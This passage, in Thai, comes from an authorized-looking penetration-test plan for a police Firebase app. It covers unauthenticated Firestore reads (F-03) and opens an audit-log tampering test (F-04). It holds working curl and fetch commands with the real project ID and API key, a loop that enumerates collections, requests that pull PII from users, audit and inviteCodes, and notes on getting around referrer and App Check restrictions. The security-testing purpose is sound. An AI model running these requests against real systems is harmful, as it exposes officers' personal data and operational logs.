เต็มเป็น 'ทางเลือก/ข้ามได้ถ้าพิสูจน์แล้ว'. (5) [เพิ่ม false-positive traps] field-name mismatch (ยืนยัน Object.keys ใน Step 1), revert-ถูกปฏิเสธ (เช็ค MATCH ORIGINAL? และหยุดถ้าไม่ตรง), validation-vs-pin. (6) [แก้ cleanup] เพิ่มการยืนยัน MATCH ORIGINAL? === true, และ signOut เพื่อยกเลิก session ของ token ที่ copy (ระบุชัดว่า ID token revoke เองไม่ได้ หมดอายุใน ~1 ชม.). (7) [ปรับ confidence] ลดจาก High เป็น Medium — หลักฐานเป็น client-side ล้วน ยืนยันแค่ว่า client พยายามเขียน ไม่ได้พิสูจน์ว่าเซิร์ฟเวอร์ยอมรับ; ตัวชี้ขาดคือ firestore.rules ที่ยังไม่ได้อ่าน จึงเน้นทางลัด 'อ่าน firestore.rules match /users/{uid}' เป็นวิธียืนยันสาเหตุรากที่เร็วสุดและไม่ต้องเขียนระบบจริงเลย. ด้าน technical: REST URL shape (/(default)/documents/users/{uid}, updateMask.fieldPaths ซ้ำได้สองค่า, --data fields.stringValue/booleanValue), getIdToken() await, get({source:'server'}) ใน compat SDK v10 — ทั้งหมดถูกต้องตามที่ดราฟต์ใช้ จึงคงไว้ เพิ่มแค่ SDK/currentUser readiness check และ snap.exists check กันพลาด

---

## F-03 — Unauthenticated read of Firestore collections via REST API (public apiKey, no Firebase Auth ID token) — police-rtm62-cr

| | |
|---|---|
| **ความรุนแรง** | 🔴 Critical |
| **ประเภท** | Broken Access Control / Security Misconfiguration ที่ชั้น firestore.rules — CWE-306 (Missing Authentication for Critical Function), CWE-284 (Improper Access Control); OWASP API1:2023 (BOLA) / API5:2023 (Broken Function Level Authorization); A01:2021 Broken Access Control. ละเมิดเจตนา NFR-21 (จำกัดการมองเห็นตาม station/บทบาท) ตั้งแต่ชั้น "ต้องล็อกอินก่อน". |
| **ความมั่นใจ** | medium — เหตุผล: จากหลักฐานฝั่ง client อย่างเดียว ยืนยันได้ "สูง" ว่า firestore.rules คือจุดบังคับใช้เพียงจุดเดียว (ไม่มี custom backend, ทุก read/write เป็น client-direct) และผลกระทบจะ Critical ถ้าช่องโหว่มีจริง. แต่ "สถานะเปิด/ปิดจริง" ของแต่ละ collection ไม่สามารถทราบได้จากหลักฐาน client อย่างเดียว — ต้องรันการทดสอบ read-only นี้จึงจะเลื่อนเป็น high/confirmed. จึงให้ confidence = medium (plausible-to-likely, ยังไม่ confirmed จนกว่าจะเห็น HTTP 200 + documents ที่มี field จริงโดยไม่มี token). |

**วัตถุประสงค์:** พิสูจน์ว่า collection ใดในชุดที่รู้จัก (users, roster, forcePlan, forceMonths, teamRoster, inviteCodes, audit, photos, config และชื่อ collection อื่นที่อาจมีจริง เช่น orders/incidents/stationInbox ที่เห็นในโค้ด) ยอมคืนเอกสารให้ client ที่ส่งมาเพียง public apiKey โดยไม่มี Firebase Auth ID token เลย. เนื่องจากแอปไม่มี backend เอง (เบราว์เซอร์คุยกับ Firestore ตรง) การควบคุมการเข้าถึงทั้งหมดอยู่ที่ firestore.rules เท่านั้น — ถ้า rules เปิดอ่าน (allow read/list/get: if true หรือไม่เช็ก request.auth) ใครก็ได้บนอินเทอร์เน็ตจะอ่าน PII ของเจ้าหน้าที่ (users), log ปฏิบัติการ (audit) และรหัสเชิญสมัคร (inviteCodes ที่โยงไปปลอม FR-106) ได้ทันที. การทดสอบนี้เป็น read-only ล้วน (GET + pageSize=1) ไม่เขียน ไม่ลบ ไม่แตะข้อมูลจริง และไม่แตะ firestore.rules.

**เงื่อนไขก่อนทดสอบ (Preconditions):**
- ไม่ต้องมีบัญชี/ไม่ต้องล็อกอิน — จุดสำคัญคือ context ที่ไม่มี session เลย (anonymous, ไม่มี ID token). บัญชีสิทธิ์ต่ำ (เช่น PATROL_MOBILE) ที่อาจารย์ให้ เป็นเพียงตัวเลือกเสริมไว้เทียบผล authenticated vs unauthenticated ไม่จำเป็นต่อ finding นี้
- ค่า config สาธารณะของ Firebase (ฝังในไฟล์ JS ไม่ใช่ความลับ): projectId = police-rtm62-cr, apiKey = AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc
- terminal ที่มี curl จริง (curl.exe บน Windows หรือ Git Bash/WSL) — ห้ามใช้ alias curl ของ PowerShell (Invoke-WebRequest) เพราะ parse URL/quoting ต่างกัน. curl จาก terminal คือหลักฐานหลักเพราะไม่มี state ของ browser/SDK ติดไปเลย
- (เสริม) Chrome Incognito ที่ไม่ได้ล็อกอินเข้าแอป ไว้ยืนยันซ้ำ + ดูแท็บ Network ว่าคำขอไม่มี Authorization header
- เส้นทางออกเน็ตถึง firestore.googleapis.com
- (เสริม) Burp Suite เพื่อยืนยันว่าไม่มี Authorization/App-Check header; Firebase CLI + Local Emulator Suite สำหรับขั้น re-verify หลังแก้ rules
- มีหนังสืออนุญาตจากอาจารย์ผู้คุมสอบ และทดสอบเฉพาะในขอบเขตที่ได้รับอนุญาต (read-only)

**เครื่องมือ:**
- curl (curl.exe / Git Bash / WSL — ไม่ใช่ alias ของ PowerShell)
- Chrome DevTools Console + Network tab ใน Incognito ที่ไม่ได้ล็อกอิน (ยืนยันซ้ำ)
- Burp Suite (ตัวเลือก: Repeater ยืนยันว่าไม่มี Authorization/X-Firebase-AppCheck header และเทียบ list endpoint กับ get รายเอกสาร)
- Firebase Local Emulator Suite + rules unit tests (เฉพาะขั้นแก้แล้ว re-verify ไม่แตะ production)

**ขั้นตอน:**

**1. เตรียม context ที่ไม่มี session จริง แล้วตั้งตัวแปรฐานใน terminal ที่มี curl จริง. ทุกคำสั่งต่อไปนี้ 'ต้องไม่มี' Authorization header และ 'ต้องไม่มี' X-Firebase-AppCheck header มีแค่พารามิเตอร์ key= (ซึ่งเป็นแค่ตัวระบุโปรเจกต์/โควตา ไม่ใช่การยืนยันตัวตน). curl เป็นหลักฐานหลักเพราะไม่พก state ใด ๆ ของ browser/SDK**

```bash
API="AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc"
PROJ="police-rtm62-cr"
BASE="https://firestore.googleapis.com/v1/projects/$PROJ/databases/(default)/documents"
```

_ผลที่ควรเห็น:_ ตัวแปรถูกตั้งค่า, ไม่มีการล็อกอิน, ยังไม่ส่งคำขอใด

**2. ยิง config (ความอ่อนไหวต่ำ) ก่อน พร้อม -v เพื่อพิสูจน์ว่า request ที่ส่งออกไป 'ไม่มี' Authorization header จริง และดู status line + headers + ต้น body. การใช้ -v สำคัญเพราะเป็นหลักฐานยืนยันว่าเป็น request แบบ anonymous**

```bash
curl -sv "$BASE/config?pageSize=1&key=$API" 2>&1 | head -c 2500
```

_ผลที่ควรเห็น:_ ในส่วน '> ' (request headers) ต้องไม่มีบรรทัด 'Authorization:' และไม่มี 'X-Firebase-AppCheck:'. ในส่วน response: HTTP 200 + body มี "documents": [...] พร้อม field จริง = อ่านได้โดยไม่ยืนยันตัวตน. ถ้า 403 ให้ดู field "status"/"message" ว่าเป็น PERMISSION_DENIED (rules) หรือเหตุผลอื่น (ดู falsePositiveNotes เรื่อง App Check / API key referrer)

**3. วนลูปนับ HTTP status ของทุก collection ที่รู้จัก รวมชื่อที่พบในโค้ดแต่ไม่อยู่ใน 9 ตัว (orders, incidents, stationInbox) เพราะ rules ตั้งแยกราย collection — 403 ที่ตัวหนึ่งไม่ได้แปลว่าทั้งฐานปลอดภัย และ 404/empty ของชื่อที่เดาอาจแปลว่า collection ไม่มีอยู่ ไม่ใช่ว่าปลอดภัย**

```js
for c in users roster forcePlan forceMonths teamRoster inviteCodes audit photos config orders incidents stationInbox; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "$BASE/$c?pageSize=1&key=$API")
  echo "$code  $c"
done
```

_ผลที่ควรเห็น:_ ได้ตารางเช่น "200  users / 403  roster / 200  audit ...". ทุกบรรทัด 200 คือ collection ที่ต้องตรวจ body ต่อ; 403 PERMISSION_DENIED = ถูกป้องกันด้วย rules; 400 = ปัญหา quoting/URL (ไม่ใช่ผลด้านความปลอดภัย); 404 = collection อาจไม่มีอยู่

**4. สำหรับ collection ที่ได้ 200 ให้ดึง 'หนึ่ง' เอกสาร (pageSize=1) มายืนยันว่าเป็นข้อมูลจริง ไม่ใช่ envelope ว่าง. เน้นตัวกระทบสูง: users (PII), audit (log ปฏิบัติการ), inviteCodes (ใช้ปลอมสมัคร FR-106). ดึงทีละ 1 เอกสารเท่านั้น ห้าม dump ทั้ง collection**

```js
for c in users audit inviteCodes; do
  echo "===== $c ====="
  curl -s "$BASE/$c?pageSize=1&key=$API" | head -c 2000
  echo
done
```

_ผลที่ควรเห็น:_ เห็น field จริงโดยไม่มี token: users -> role, station, email, name, active, mustChangePassword ฯลฯ; audit -> รายการ log; inviteCodes -> code/active = ยืนยันช่องโหว่และผลกระทบ. ถ้าได้ "{}" (ไม่มีคีย์ documents) = อ่านได้แต่ collection ว่าง/ไม่มี ยังไม่ใช่หลักฐานข้อมูลรั่วโดยตรง (ดู falsePositiveNotes)

**5. ยืนยันซ้ำจากเบราว์เซอร์ใน Incognito ที่ 'ไม่ได้ล็อกอิน': เปิด DevTools Console แล้วยิง raw fetch (ไม่ใช้ Firebase SDK). หมายเหตุสำคัญ — raw fetch ไปยัง firestore.googleapis.com เป็น cross-origin และ Firebase ไม่ใช้คุกกี้ในการยืนยันตัวตน ดังนั้น raw fetch 'จะไม่' แนบ ID token ให้อัตโนมัติ (ต่างจากการเรียกผ่าน firebase.firestore() ของ SDK ซึ่งแนบ token ให้). นี่คือการทดสอบ anonymous ที่สะอาด แต่ให้ตรวจแท็บ Network ซ้ำว่าไม่มี Authorization header**

```js
fetch("https://firestore.googleapis.com/v1/projects/police-rtm62-cr/databases/(default)/documents/users?pageSize=1&key=AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc")
  .then(r => r.text().then(t => console.log(r.status, t.slice(0,300))))
```

_ผลที่ควรเห็น:_ พิมพ์ "200 ...documents..." (ช่องโหว่) หรือ "403 ...PERMISSION_DENIED" (ปลอดภัย). ในแท็บ Network คำขอนี้ต้องไม่มี header Authorization เลย. อย่าใช้ firebase.firestore() จาก console ของแท็บที่ล็อกอิน เพราะ SDK จะแนบ token และทำให้สรุปผิดว่า 'อ่านได้โดยไม่ล็อกอิน'

**6. ทดสอบ get รายเอกสารตรง (rule 'get' ต่างจาก 'list') โดยใช้ document id ที่ 'เป็น Firestore document id จริง'. ข้อควรระวัง: ค่าจาก deep link (?k=<orderId>, ?o=INC-DDU19Z) อาจเป็นค่าใน field ไม่ใช่ document-path id และอาจอยู่ใน collection ที่ไม่ใช่ใน 9 ตัว (เช่น orders/incidents). ต้องยืนยัน path จริง (collection/docId) ก่อน มิฉะนั้นจะได้ 404/403 'ด้วยเหตุผลผิด' = false negative. ถ้าไม่ทราบ path จริง ให้ข้ามการสรุป secure จากขั้นนี้**

```js
# แทน <COLLECTION>/<REAL_DOC_ID> ด้วย path จริงที่ยืนยันแล้ว (เช่นจากโครงสร้างใน rtm-firebase.js)
curl -s -o /dev/null -w "%{http_code}\n" "$BASE/<COLLECTION>/<REAL_DOC_ID>?key=$API"
# เทียบกับ list endpoint ของ collection เดียวกัน (อาจปิด list แต่เปิด get หรือกลับกัน)
```

_ผลที่ควรเห็น:_ เทียบ list vs get: ถ้าอย่างใดอย่างหนึ่งได้ 200 + ข้อมูลจริง = ช่องโหว่. 403 PERMISSION_DENIED ทั้งคู่ = ถูกป้องกัน. 404 NOT_FOUND = เอกสาร/path ไม่มี (อย่าสรุปว่า secure จาก 404 — แปลว่า test ผิด path)

**7. สรุปผลเทียบเกณฑ์ vulnerable/safe และบันทึกหลักฐานโดยปิดบัง PII ก่อนบันทึก. เก็บตาราง status ของทุก collection + ตัวอย่าง body ที่ redact แล้ว + หลักฐาน -v ว่าไม่มี Authorization header**

```js
# ไม่มีคำสั่ง: รวบรวมตาราง status จาก step 3 + ตัวอย่าง body ที่ปิดบัง PII จาก step 2/4/5 + ส่วน request headers จาก step 2 (-v)
```

_ผลที่ควรเห็น:_ ระบุได้ชัดว่าแต่ละ collection เป็น vulnerable (200 + documents มี field จริง โดย request ไม่มี token) หรือ secure (403 PERMISSION_DENIED)


**❌ ผลเมื่อมีช่องโหว่:** คำขอที่ไม่มี Authorization header และไม่มี App-Check header (มีแค่ key=<apiKey>) ได้รับ HTTP 200 และ body มี \"documents\": [...] ที่บรรจุ field จริง เช่น role/station/email/name ใน users, รายการ log ใน audit, หรือ code/active ใน inviteCodes — แปลว่าใครก็ตามบนอินเทอร์เน็ต (ไม่ต้องล็อกอิน) อ่านข้อมูลได้ = ยืนยันช่องโหว่ Critical. แม้เพียง collection เดียวที่ตอบ 200 + documents (จาก list endpoint หรือ get รายเอกสาร) ก็ถือว่า vulnerable. ความรุนแรงสูงเป็นพิเศษสำหรับ users (PII เจ้าหน้าที่), audit (ข่าวกรองเชิงปฏิบัติการ) และ inviteCodes (นำไปปลอมสมัครข้าม FR-106).

**✅ ผลเมื่อปลอดภัย:** ทุก collection ตอบ HTTP 403 พร้อม body ที่มี \"status\": \"PERMISSION_DENIED\" / ข้อความ \"Missing or insufficient permissions\" เมื่อคำขอ 'ไม่มี token' = firestore.rules บังคับอย่างน้อย request.auth != null แล้ว ถือว่าปลอดภัยสำหรับ finding นี้ (ทั้ง list และ get). ข้อควรระวังในการตีความ: (1) HTTP 200 ที่ body เป็น \"{}\" ไม่นับเป็นข้อมูลรั่วโดยตรง แต่ยังไม่ปลอดภัยสมบูรณ์ เพราะ list rule อาจเปิดอยู่แต่ collection ว่าง; (2) 403 ที่ไม่ใช่ PERMISSION_DENIED (เช่นจาก App Check หรือ API key referrer restriction) ไม่ได้พิสูจน์ว่า rules ปลอดภัย — ต้องแยกเหตุผลตาม falsePositiveNotes; (3) 404 NOT_FOUND บน get แปลว่า path ผิด ไม่ใช่ secure.

**หลักฐานที่ต้องเก็บ:**
- ตารางสรุป HTTP status ของทุก collection ที่ทดสอบ (step 3) พร้อม timestamp และโฮสต์ปลายทาง firestore.googleapis.com
- ผลลัพธ์ curl -v (step 2) ที่โชว์ว่า request headers 'ไม่มี' Authorization และ 'ไม่มี' X-Firebase-AppCheck + บรรทัด HTTP 200
- ตัวอย่าง body ที่ตอบกลับ 1 เอกสาร (pageSize=1) ของ collection ที่เปิด — ใช้ config (ไม่อ่อนไหว) เป็นหลักฐานหลัก และ users/audit/inviteCodes อย่างละ 1 เอกสาร (redact แล้ว) เพื่อโชว์ผลกระทบ
- สกรีนช็อต Incognito: ยืนยันสถานะ 'ไม่ได้ล็อกอิน' + ผล console fetch (status+ต้น body) + แท็บ Network ที่แสดงว่าคำขอไม่มี Authorization header
- (ถ้าทดสอบ get) ผลเทียบ list endpoint vs get รายเอกสาร ของ collection เดียวกัน พร้อม path จริงที่ใช้
- (ถ้าใช้ Burp) สกรีนช็อต Repeater ที่เห็น request ไม่มี Authorization/App-Check header และ response
- คำเตือน redaction PII: ปิดบัง (black-bar / [REDACTED]) ค่าในฟิลด์ที่ระบุตัวบุคคล — name, email, เบอร์โทร, badge/callsign ที่โยงเจ้าหน้าที่จริง, uid, token ใด ๆ. เก็บเฉพาะ 'ชื่อฟิลด์' เป็นหลักฐานพอ ไม่ต้องเก็บ 'ค่า'. ใช้ pageSize=1 เสมอ อย่าแคปทั้ง collection. ลบไฟล์ response ดิบที่ยังไม่ปิดบังทันทีหลังทำรายงานเสร็จ

**🧹 การคืนค่า (Cleanup):** PoC นี้เป็น READ-ONLY ล้วน (ส่งเฉพาะ GET + pageSize=1) ไม่เขียน ไม่แก้ ไม่ลบเอกสารใด ไม่สร้างบัญชี ไม่แตะ firestore.rules ดังนั้น 'ไม่มีข้อมูลบน production ที่ต้อง revert'. การเก็บกวาดฝั่งผู้ทดสอบ (บังคับทำเพื่อลด PII ค้าง): (1) ลบไฟล์ response ดิบ/HAR/สกรีนช็อตที่มี PII ยังไม่ปิดบังอย่างปลอดภัย เหลือเฉพาะหลักฐานที่ redact แล้ว; (2) ล้าง scrollback/history ของ terminal หากมี PII ที่ถูก dump; (3) ปิดหน้าต่าง Incognito และล้าง Burp history ที่มีข้อมูลจริง. ขั้น re-verify หากรัน Firebase Emulator ให้หยุด/ลบ emulator (ไม่แตะ production อยู่แล้ว). หมายเหตุ: ถ้าในระหว่างทดสอบเผลอล็อกอินด้วยบัญชีเสริม (PATROL_MOBILE) ให้ sign-out และไม่ต้องทำอะไรกับข้อมูลเพราะไม่ได้เขียนสิ่งใด.

**⚠️ กับดัก False-Positive/Negative:** 1) กับดักล็อกอิน/SDK (false 'vulnerable' ที่ต้องกันให้แน่น): ถ้าเรียกผ่าน Firebase SDK (firebase.firestore()) หรือเพิ่ม header Authorization เอง จะได้ข้อมูลแบบ authenticated แล้วสรุปผิดว่า 'อ่านได้โดยไม่ล็อกอิน'. หมายเหตุที่แก้จากดราฟต์เดิม: raw fetch() ไปยัง firestore.googleapis.com เป็น cross-origin และ Firebase ไม่ใช้คุกกี้ auth ดังนั้น raw fetch 'จะไม่' แนบ token อัตโนมัติแม้เปิดในแท็บที่ล็อกอิน — ความเสี่ยงจริงอยู่ที่การใช้ SDK ไม่ใช่ raw fetch. ใช้ curl -v จาก terminal เป็นหลักฐานหลัก และตรวจ Network ว่าไม่มี Authorization header.
2) 200 body ว่าง = '{}' (ไม่มีคีย์ documents): แปลว่าอ่านได้แต่ collection ว่าง/ไม่มี ไม่ใช่หลักฐาน 'ข้อมูลรั่ว'. ให้พิสูจน์การเปิดอ่านด้วย collection ที่รู้ว่ามีข้อมูล (config/users). แต่ 200 ว่างก็บ่งชี้ว่า list rule อาจเปิดอยู่ จึงยังไม่ secure สมบูรณ์.
3) apiKey เป็นตัวลวง: การ 'พบ apiKey' หรือ 'ยิงถึง endpoint ได้' ไม่ใช่ช่องโหว่ (apiKey เปิดเผยโดยออกแบบ). ช่องโหว่คือการได้ 'field ข้อมูลจริง' กลับมาโดยไม่มี token. อย่ารายงานเป็น 'API key leak'.
4) กฎราย collection: 403 ที่ users ไม่ได้แปลว่าทั้งฐานปลอดภัย — ต้องทดสอบครบทุก collection (รวม audit/config/inviteCodes และชื่ออื่นที่พบในโค้ด เช่น orders/incidents/stationInbox) เพราะ rule ตั้งแยกต่อ collection.
5) 400 Bad Request != 403: 400 มักเกิดจาก quoting/escape ผิด เช่น วงเล็บใน (default) หรือ ?/& ถูก shell ตีความ (โดยเฉพาะ PowerShell ที่ curl เป็น alias ของ Invoke-WebRequest). ใช้ curl.exe/Git Bash และใส่ URL ในเครื่องหมายคำพูด. เฉพาะ 403 PERMISSION_DENIED เท่านั้นที่แปลว่า secure.
6) 429/quota != secure: rate limit/โควตาเป็นการจำกัดอัตรา ไม่ใช่การควบคุมการเข้าถึง อย่าสรุปว่า collection ปลอดภัยเพราะโดน 429.
7) กับดัก App Check (เพิ่มใหม่): ถ้าได้ 403 ให้ดู status/message ให้ชัด — ถ้าเป็น App Check enforcement (เช่น message เกี่ยวกับ 'app attestation'/'App Check token') นั่นคือคนละ control กับ firestore.rules ไม่ได้พิสูจน์ว่า rules ปลอดภัย และ App Check มีวิธี bypass ต่างหาก. ให้บันทึกแยก และยังต้องประเมิน rules ด้วยวิธีอื่น (เช่น emulator review) ก่อนสรุป secure.
8) กับดัก API key restriction: 403 ด้วยเหตุผล 'API_KEY_HTTP_REFERRER_BLOCKED'/'requests-from-referer blocked' = ข้อจำกัดที่ตัว API key ไม่ใช่ firestore.rules และ bypass ได้ด้วยการตั้ง header Referer/Origin ให้ตรง whitelist — บันทึกแยก อย่าเหมารวมว่า rules ปลอดภัย.
9) list vs get และ subcollection/runQuery: บางครั้งปิด list (collection endpoint 403) แต่เปิด get รายเอกสาร หรือกลับกัน — ต้องทดสอบทั้งสอง. list endpoint แสดงเฉพาะเอกสาร top-level ของ collection เท่านั้น ไม่เห็น subcollection; ข้อมูลที่อยู่ใน subcollection ต้องทดสอบที่ path ของมันเอง (หรือใช้ endpoint :runQuery ซึ่งอยู่ภายใต้ rule 'list' เช่นกัน). 404 NOT_FOUND บน get = path/doc id ผิด (เช่นเอา INC-DDU19Z ซึ่งอาจเป็นค่าใน field ไม่ใช่ document id มาใช้) ไม่ใช่ secure.
10) station-field mismatch: ไม่เกี่ยวกับ finding นี้ซึ่งเป็นการทดสอบ unauth แบบ binary — กับดักชื่อฟิลด์ station เป็นของ finding เรื่อง authenticated scoping (IDOR/NFR-21 ชั้น role) ไม่ใช่ F-03. อย่านำมาปนในการสรุปผลขั้น unauth.

**🛠️ เชื่อมกับการแก้ไข:** แก้ที่ firestore.rules เท่านั้น (ไม่มี backend ให้แก้). รากของปัญหาคือมี collection ที่ตั้ง allow read/list/get: if true หรือไม่ตรวจ request.auth. แนวทาง: (1) default deny: match /{document=**} { allow read, write: if false; } (2) บังคับ request.auth != null เป็นพื้นฐานของทุก collection (3) เพิ่ม scoping ตามบทบาท/สถานีให้ตรง NFR-21 และหลัก least-privilege/PII-minimization (DEPUTY_CMDR เห็นทั้งจังหวัดแต่ callsign-only ไม่เห็น PII เต็ม). โครงตัวอย่าง: rules_version='2'; service cloud.firestore { match /databases/{database}/documents { match /{document=**} { allow read, write: if false; } function signedIn(){return request.auth!=null;} function me(){return get(/databases/$(database)/documents/users/$(request.auth.uid)).data;} match /users/{uid}{ allow read: if signedIn() && (uid==request.auth.uid || (me().role in ['STATION_CMD','CENTER_191','ADMIN'] && resource.data.station==me().station)); } match /audit/{d}{ allow read: if signedIn() && me().role in ['STATION_CMD','DEPUTY_CMDR','CENTER_191','ADMIN']; allow write: if false; } match /inviteCodes/{c}{ allow read: if signedIn() && me().role in ['DUTY_20','STATION_CMD','ADMIN']; } match /config/{d}{ allow read: if signedIn(); allow write: if false; } /* roster, forcePlan, forceMonths, teamRoster, photos: signedIn() + station scope; และ collection อื่น เช่น orders/incidents/stationInbox ต้องกำหนด rule ชัดเจนด้วย */ } }. ลบ allow ... if true ทุกจุด ห้ามพึ่ง apiKey หรือการกรองฝั่ง client เป็นการควบคุมการเข้าถึง. ควรพิจารณาเปิด App Check เป็น defense-in-depth (ไม่ใช่แทน rules). Re-verify: รัน Firebase Local Emulator Suite + rules unit tests ครบทุก collection (ทั้ง list/get/subcollection) แล้ว deploy จากนั้นรัน PoC นี้ซ้ำกับ production — ทุก collection ต้องตอบ 403 PERMISSION_DENIED เมื่อไม่ล็อกอิน. หมายเหตุสำคัญ: finding นี้ควรประเมินคู่กับการเขียนที่ client เป็นผู้ริเริ่มทั้งหมด (signup set role/active ~line 699, approval set active:true/approvedBy ~line 746, audit write ~line 453/868, inviteCodes set/update ~line 731/740) ซึ่งต้องล็อก write rules ด้วย ไม่ใช่แค่ read — มิฉะนั้นผู้โจมตีอาจ self-approve/ยกระดับสิทธิ์ข้าม FR-106 ได้ (เป็นอีก finding ที่เชื่อมโยง).

**📝 บันทึกจากการรีวิว (adversarial):** สิ่งที่แก้/เพิ่มจากดราฟต์ (adversarial review): (1) แก้ false positive สำคัญเรื่องเบราว์เซอร์: ดราฟต์เดิมระบุว่า raw fetch จากแท็บที่ล็อกอินจะ 'ได้ข้อมูลแบบ authenticated' ซึ่งไม่ถูกต้อง — raw fetch ไป cross-origin Firestore ไม่แนบ ID token อัตโนมัติ (Firebase ไม่ใช้คุกกี้ auth); ความเสี่ยงจริงคือการใช้ Firebase SDK (firebase.firestore()) ที่แนบ token ให้. ปรับให้ curl -v จาก terminal เป็นหลักฐานหลักและเพิ่มการพิสูจน์ว่า request ไม่มี Authorization header. (2) เพิ่มกับดัก App Check: 403 อาจมาจาก App Check enforcement ไม่ใช่ rules — ต้องแยกจาก PERMISSION_DENIED ก่อนสรุป. (3) เพิ่ม caveat deep-link document id: ค่า ?k=orderId / ?o=INC-DDU19Z อาจเป็นค่าใน field หรืออยู่ใน collection ที่ไม่อยู่ใน 9 ตัว (orders/incidents/stationInbox พบในโค้ด) — ต้องใช้ Firestore document path จริงใน get มิฉะนั้น 404/403 ด้วยเหตุผลผิด = false negative; และเพิ่มชื่อ collection เหล่านี้เข้า loop enumeration เพราะ rules ตั้งแยกต่อ collection. (4) เพิ่มหมายเหตุ list vs get + subcollection/runQuery: list endpoint เห็นเฉพาะเอกสาร top-level, ข้อมูลใน subcollection ต้องทดสอบที่ path ของมัน. (5) ตั้ง confidence เป็นสเกลที่ร้องขอ = medium พร้อมเหตุผล (สถาปัตยกรรมยืนยันได้สูงว่า rules คือจุดบังคับใช้เดียว แต่สถานะเปิด/ปิดจริงพิสูจน์จาก client อย่างเดียวไม่ได้ จึงยังไม่ confirmed). (6) ชี้ว่ากับดัก 'station field mismatch' ที่ review guideline กล่าวถึงเป็น N/A กับ F-03 (เป็นของ finding authenticated scoping) จึงไม่นำมาปนเพื่อกันการสรุปผิด. (7) เพิ่ม -v ในขั้นหลักเพื่อเก็บหลักฐานว่าไม่มี Authorization/App-Check header, เพิ่มการจัดการ 404 NOT_FOUND, และคง trap เดิมที่ถูกต้อง (400≠403, 429, referrer restriction, empty-body, apiKey red herring, per-collection). ความถูกต้องเชิงเทคนิค: ยืนยัน URL shape ของ list ({collectionId}) และ get ({collectionId}/{documentId}) ถูกต้อง, pageSize เป็น param ของ list ที่ถูกต้อง, และการส่งเฉพาะ ?key= โดยไม่มี Authorization ทำให้ rules เห็น request.auth == null ตามที่ต้องการ. ทุกขั้นตอน read-only, non-destructive, ไม่แตะ production rules; ไม่ได้รัน/ยิงคำขอใดกับระบบจริงในการจัดทำเอกสารนี้.

---

## F-04 — Audit Log Tampering — ปลอม/แก้ไข/ลบ audit log ผ่าน Firestore โดยตรง (client-side writes; กฎต้องบังคับ immutability + identity binding บน collection `audit`)

| | |
|---|---|
| **ความรุนแรง** | 🟠 Medium–High. ถ้า update หรือ delete entry ได้ หรือสร้าง entry โดยปลอม uid ของผู้อื่นได้ = High (ลบ/ใส่ร้ายในร่องรอยการสั่งการ 191). ถ้า uid ถูกผูกแล้ว แต่ยังตั้ง actor/station เป็นค่าใดก็ได้ขณะใช้ uid ตัวเอง = Medium (integrity gap: attribute การกระทำไปสถานี/เจ้าหน้าที่อื่นได้ ทั้งที่ uid ที่ฝังไว้เป็นของเรา). ถ้าทำได้แค่ self-attributed entry ด้วย identity จริง = Low–Medium |
| **ประเภท** | Broken Access Control / Audit Trail Tampering — Firestore rules ไม่บังคับ append-only (immutability) และ/หรือไม่ผูก identity ของ actor/uid/station กับผู้ล็อกอินจริง บน `audit` (CWE-284 Improper Access Control, CWE-345 Insufficient Verification of Data Authenticity, CWE-117 Improper Neutralization of Log Output). หมายเหตุสำคัญ: กฎที่เสนอในรายงาน (report/firestore.rules บรรทัด 110-112) ผูกเฉพาะ `uid == request.auth.uid` เท่านั้น — ไม่ผูก actor/station — จึงมี integrity gap ตกค้างแม้แก้ตามที่เสนอ |
| **ความมั่นใจ** | medium — มีเฉพาะหลักฐานฝั่ง client (รายงานระบุสถานะ F-04 = "รอยืนยัน") + ไฟล์กฎที่ "เสนอ" (report/firestore.rules) ซึ่งยังไม่ยืนยันว่า deploy จริงบน live แล้วหรือยัง. สองสถานการณ์: (1) ถ้า live ยังเป็นกฎเดิมหลวม ๆ -> update/delete/forge ทำได้ทั้งหมด = High ตรง ๆ; (2) ถ้า live ใช้กฎที่เสนอแล้ว -> forge-other-uid/update/delete ถูกปิด แต่การปลอม actor/station ด้วย uid ตัวเองยังทำได้ = Medium ตกค้าง. ทั้งสองกรณีมีโอกาสพบอย่างน้อย Medium แต่ยืนยันแน่ชัดได้ต่อเมื่อรันจริงด้วยบัญชีที่ผู้สอนจัดให้ (เอกสารล้วน ยังไม่รันตาม safety constraint) |

**วัตถุประสงค์:** พิสูจน์ว่าผู้ใช้ที่ล็อกอิน (แม้สิทธิ์ต่ำสุด PATROL_MOBILE) เขียนตรงไป Firestore โดยเลี่ยง UI เพื่อ (1) สร้าง entry ที่ uid เป็นของผู้อื่น (forge identity), (2) สร้าง entry ที่ uid เป็นของเราแต่ actor/station เป็นค่าปลอม (residual attribution forgery ที่กฎที่เสนอยังไม่ปิด), (3) update แก้ entry, (4) delete ลบ entry ได้หรือไม่ — เพื่อตัดสินว่า audit trail เป็น tamper-proof/append-only และ identity-bound จริงหรือไม่ โดยวัดผลจาก "ผลลัพธ์ของคำสั่งเขียนเอง" (promise/HTTP status) ไม่ใช่การอ่านกลับ (เพราะ read ของ audit ถูกปิดสำหรับ PATROL_MOBILE อยู่แล้ว)

**เงื่อนไขก่อนทดสอบ (Preconditions):**
- บัญชีทดสอบที่ผู้สอนจัดให้ role ต่ำสุด PATROL_MOBILE ที่ login สำเร็จและ active แล้ว (เพื่อพิสูจน์ว่าแม้สิทธิ์ต่ำสุดก็ปลอม/แก้/ลบได้)
- รู้ uid, email, station จริงของบัญชีทดสอบ อ่านจาก users/{uid} ของตัวเอง (users read rule อนุญาตให้อ่านเอกสารตัวเอง) ไว้ทำ control create และตีความผล
- ต้องออนไลน์ตลอดการทดสอบ — สำคัญมาก เพื่อให้ promise ของ add/update/delete resolve เฉพาะเมื่อ server ยอมรับจริง และ reject เป็น permission-denied เมื่อถูกปฏิเสธ (กัน false positive จาก offline/local cache)
- สำคัญ — จัดเตรียมช่องทาง cleanup ล่วงหน้ากับผู้สอน/แอดมิน: เพราะถ้าระบบปลอดภัย (audit อ่านไม่ได้ + delete:if false) ผู้ทดสอบจะลบ POC doc ที่สร้างสำเร็จด้วยตนเองไม่ได้ ต้องให้แอดมินลบผ่าน Firebase Console/Admin SDK โดยอ้าง doc id ที่จดไว้ และ field บรรยายที่ขึ้นต้น 'POC-TEST-F04'
